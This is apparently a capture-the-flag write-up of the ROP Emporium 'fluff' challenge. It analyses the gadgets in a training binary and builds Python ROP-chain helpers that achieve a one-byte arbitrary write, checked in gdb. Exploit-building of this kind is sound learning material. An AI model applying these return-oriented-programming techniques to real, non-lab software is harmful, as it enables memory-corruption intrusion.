# fluff

The sparse [challenge description](https://ropemporium.com/challenge/fluff.html)
looks ominous -- as does its epigram:

> "What a pain" ~mttaggart

In a nutshell, we need to call `print_file()` like we did in the two previous
challenges, but can expect the gadgets to be less convenient to work with.

## Protections

For initial triage, I have come to prefer `checksec` over the verbose output of
`rabin2 -I`.

```sh
$ checksec fluff
[*] '/home/------/rop_emporium_all_challenges/06_fluff/fluff'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
```

Our challenge binary has the expected NX protections, but no PIE or stack
canaries. :no_entry_sign: :pie: :baby_chick:

## What do we have to work with?

The usual `objdump -M intel -d fluff | less` reveals the characteristic "easy
button" to call `print_file()`, but the `questionableGadgets`

```sh
0000000000400617 <usefulFunction>:
  400617:       55                      push   rbp
  400618:       48 89 e5                mov    rbp,rsp
  40061b:       bf c4 06 40 00          mov    edi,0x4006c4
  400620:       e8 eb fe ff ff          call   400510 <print_file@plt>
  400625:       90                      nop
  400626:       5d                      pop    rbp
  400627:       c3                      ret

0000000000400628 <questionableGadgets>:
  400628:       d7                      xlat   BYTE PTR [rbx]
  400629:       c3                      ret
  40062a:       5a                      pop    rdx
  40062b:       59                      pop    rcx
  40062c:       48 81 c1 f2 3e 00 00    add    rcx,0x3ef2
  400633:       c4 e2 e8 f7 d9          bextr  rbx,rcx,rdx
  400638:       c3                      ret
  400639:       aa                      stos   BYTE PTR [rdi],al
  40063a:       c3                      ret
  40063b:       0f 1f 44 00 00          nop    DWORD PTR [rax+rax*1+0x0]
```

1. I'm not familiar with [xlat](https://www.felixcloutier.com/x86/xlat:xlatb),
but Félix Cloutier says it "[l]ocates a byte entry in a table in memory, using the contents of the AL register as a table index, then copies the contents of the table entry back into the AL register."

2. It looks convenient to have `pop rdx` and `pop rcx`, but the `add` and
`bextr` that occur before the `ret` look like intentional hurdles.

    Adding a fixed value to `rcx` should be easy to account for.

    Like `xlat`, I don't know what [bextr](https://www.felixcloutier.com/x86/bextr)
    is for. Cloutier says it "Extracts contiguous bits from the first source
    operand (the second operand) using an index value and length value specified in
    the second source operand (the third operand). Bit 7:0 of the second source
    operand specifies the starting bit position of bit extraction."

3. The [stos](https://www.felixcloutier.com/x86/stos:stosb:stosw:stosd:stosq)
instruction "stores a byte, word, or doubleword from the AL, AX, or EAX register (respectively) into the destination operand. The destination operand is a memory location, the address of which is read from either the ES:EDI or ES:DI register (depending on the address-size attribute of the instruction and the mode of operation)." That instruction I've at least heard of.

I tried `ropper --inst-count 12 -f fluff --search mov` to find more gadgets by
increasing the upper bound, but nothing looked promising for an arbitrary write.
Presumably we'll use the `stos` gadget to write one byte at a time -- assuming
that we can `pop` addresses into `rdi` and place arbitrary bytes into `al`, the
lower order byte of `rax`.

Another `ropper` search dug up this convenient gadget:

```sh
0x00000000004006a3: pop rdi; ret;
```

Can we also place values into `al`? I didn't find any gadgets that I would
consider ergonomic for that purpose, so I re-read the weird ones in
`questionableGadgets`. With a bit of math, my hunch is that we can place
arbitrary bytes into `rbx` using the `bextr` gadget and then fetch them out of
`rbx` into `al` with the `xlat` gadget.

If I can manually get the first arbitrary byte following that work flow, then
perhaps I can write a function to automate the remaining bytes.

Sometimes I find it easier to understand the explanations in the
[AMD64 Architecture Programmer's Manual](https://docs.amd.com/v/u/en-US/24594_3.39_APM_Vol3)
instead of the *Intel Manual*.

Our gadget will let us pop arbitrary values into `rcx` and `rdx` that will let
us set some of the bits in `rbx`, bearing in mind that `rcx` will have `0x3ef2'
added to it before the `bextr` instruction executes.

### New Friends

In the script `exploit.py`, I named the questionable gadgets `gadget1` (`xlat`),
`gadget2` (`bextr`), and `gadget3` (`stos`). Below I will describe in prose the
usage of each until I have clear enough understanding to utilize them.

#### gadget1 - XLAT - Table Look-up Translation

Consider the following pseudocode from [XLAT/XLATB](https://www.felixcloutier.com/x86/xlat:xlatb):

```txt
IF AddressSize = 16
    THEN
        AL := (DS:BX + ZeroExtend(AL));
    ELSE IF (AddressSize = 32)
        AL := (DS:EBX + ZeroExtend(AL)); FI;
    ELSE (AddressSize = 64)
        AL := (RBX + ZeroExtend(AL));
FI;
```

Knowing that this is a 64-bit architecture, we can ignore the `ds` register.
Each call to `gadget1` will find the byte at the address stored in `rbx` plus
the offset in `al` and store that value in `al`.

To be useful, we will need to be able to place arbitrary addresses into `rbx`
and set 1-byte indices in `al`.

This gadget will let us ensure `eax` (including its lowest byte `al`) is
zeroed:

```sh
0x0000000000400610: mov eax, 0; pop rbp; ret;
```

#### gadget2 - BEXTR - Bit Field Extract

Usually my eyes glaze over at the sight of pseudocode in processor architecture
manuals, but once again this depiction of [BEXTR](https://www.felixcloutier.com/x86/bextr)
seems more readable than the prose explanation:

```txt
START := SRC2[7:0];
LEN := SRC2[15:8];
TEMP := ZERO_EXTEND_TO_512 (SRC1 );
DEST := ZERO_EXTEND(TEMP[START+LEN -1: START]);
ZF := (DEST = 0);
```

In this gadget, `rbx` is the DEST register; `rcx` is SRC1; and `rdx` is SRC2.
Since that inconvenient `add    rcx,0x3ef2` occurs immediately before the
`bextr`, this is our algorithm to set `rbx`:

1. Pop the desired value of `rbx` minus `0x3ef2` into `rcx`. Cross your fingers
we don't run into integer overflow/underflow and need to tweak it further.

2. Pop a value into `rdx` where the low order byte (`dl`) is 0 and the next one
(`dh`) is 64.

3. With the setup described above, the gadget will do exactly what we want,
right?

#### gadget3 - STOS - Store String

The [stos](https://www.felixcloutier.com/x86/stos:stosb:stosw:stosd:stosq)
instruction with opcode `0xaa` has a straightforward description:

> For 64-bit mode store AL at address RDI or EDI.

Assuming we are successful at placing arbitrary bytes into `al` with gadget1, we
can write them, one at a time, to addresses popped into `rdi` using gadget3.

## Implementation

The big picture is something like this: if we can use gadget2 to place values
into `rbx`, then we can use gadget1 to place arbitrary bytes into `al`. With
those prerequisites met, we can use gadget3 for arbitrary writes, one byte at a
time.

### Setting RBX

I wrote the following nested Python3 function inside `rop_chain()` to set `rbp`.
First I will try a ROP chain that only sets `rbp` to `0xdeadbeefdeadbeef` as a
Proof of Concept that the most complicated component is working.

```python
    gadget2 = p64(0x40062a)         # pop rdx; pop rcx; add rcx,0x3ef2;
                                    #  bextr rbx,rcx,rdx;ret

    def set_rbx(rbx: int) -> bytes:
        """Build gadget to set rbx to an arbitrary value."""
        rcx = p64(rbx - 0x3ef2)     # TODO: bounds checking
        rdx = p64(0x4000)           # 0x40 = 64 (length); 0x00 = 0 (start)
        return gadget2 + rdx + rcx
```

It worked, but I couldn't copy-and-paste `gdb` output since it was running
inside of `tmux`. That's an environmental infelicity I haven't yet figured out
how to fix.

### Setting AL

Eventually we will want to write the string "flag.txt". For now, let's see if we
can place the letter "f" (0x66) into `al`.

Using `objdump -D fluff | less` and scrolling, I found a 0x66 at `4003c8` in the
`.dynstr` section.

This was my code for setting `al`, whose correctness I again verified in `gdb`:

```python
    PAD = p64(0xffffffffffffffff)

    def zero_al() -> bytes:
        """Zero out the 'al' register."""
        # Place junk into rbp because there is a pop we don't need.
        return zero_eax + PAD

    def set_al(address: int) -> bytes:
        """Set 'al' to the byte at 'address'."""
        return zero_al() + set_rbx(address) + gadget1
```

### Arbitrary Writes

Now we'll see if we can write that "f" to the `.data` section with gadget3.

```python
    def write_byte(source: int, destination: int) -> bytes:
        """Write the byte at 'source' to 'destination'."""
        return set_al(source) + pop_rdi + p64(destination) + gadget3

    chain: bytes = b"F" * offset    # "F" padding in honor of fluff
    chain += (
        #set_rbx(0xdeadbeefdeadbeef)
        #set_al(0x4003c8)
        write_byte(0x4003c8, 0x601028)
    )
```

The first run scared me because I had omitted gadget3 from `write_byte()`, but
after finding the error, I verified that the arbitrary write worked. Since I
can't copy-and-paste, for your viewing pleasure I will hand jam a simplified
`gdb` debugging session:

```gdb
(gdb) disass questionableGadgets
Dump of assembler code for function questionableGadgets:
   0x0000000000400638 <+16>:    ret
=> 0x0000000000400639 <+17>:    stos   %al,(%rdi)
   0x000000000040063a <+18>:    ret
End of assembler dump.

(gdb) i r
rdi            0x601028            6295592

(gdb) x/1c 0x601028
0x601028:       0 '\000'

(gdb) ni
0x000000000040063a in questionableGadgets ()

(gdb) x/1c 0x601028
0x601028:       102 'f'
```

Success! Now if we can find readable addresses for the other characters in
"flag.txt", we can theoretically complete the ROP chain and print the flag.